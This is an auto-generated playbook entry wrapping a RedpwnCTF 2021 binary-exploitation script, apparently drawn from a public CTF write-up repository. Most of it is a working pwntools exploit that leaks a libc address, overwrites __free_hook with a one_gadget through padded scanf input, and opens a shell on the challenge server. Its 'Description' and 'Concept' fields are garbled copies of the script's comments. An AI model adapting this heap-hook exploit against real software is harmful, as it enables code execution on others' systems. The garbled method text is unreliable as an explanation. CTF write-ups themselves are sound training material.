# exploit.simultaneity

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E1927CA9E7D0952F`
> Repository: nobodyisnobody/write-ups
> Original path: RedpwnCTF.2021/pwn/simultaneity/exploit.simultaneity.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/RedpwnCTF.2021/pwn/simultaneity/exploit.simultaneity.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** RedpwnCTF.2021
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- we allocate a big bloc, to make it mmap just before libc offset to libc from bloc offset to __free_hook launch free hook using a lot of 0 before number in scanf

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- we allocate a big bloc, to make it mmap just before libc offset to libc from bloc offset to __free_hook launch free hook using a lot of 0 before number in scanf

## Objective

Use the documented exploit.simultaneity script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- exploit.simultaneity
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- we allocate a big bloc, to make it mmap just before libc offset to libc from bloc offset to __free_hook launch free hook using a lot of 0 before number in scanf

**Expected:** The script's inputs and assumptions match the target.

### exploitation: exploit.simultaneity

Run the documented exploit.simultaneity script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

p = remote('mc.ax', 31547)

# we allocate a big bloc, to make it mmap just before libc
p.sendlineafter('big?\n', str(256*1024*1024)+' '*1000000)
print(str(256*1024*1024))

# offset to libc from bloc
offset = 0x10000ff0

p.recvuntil('here: ', drop=True)
leak = int(p.recvuntil('\n', drop=True),16)

libc_base = leak + offset
print('libc base = {:#x}'.format(libc_base))

# offset to __free_hook
offset2 = (offset + 0x1bd8e8)/8
p.sendlineafter('far?\n', str(offset2)+' '*1000000)
print(str(offset2))

onegadgets=[0x4484f, 0x448a3, 0xe5456]

#launch free hook using a lot of 0 before number in scanf
p.sendlineafter('what?\n', '0'*10000+str(libc_base+onegadgets[1]))

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `RedpwnCTF.2021/pwn/simultaneity/exploit.simultaneity.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/RedpwnCTF.2021/pwn/simultaneity/exploit.simultaneity.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
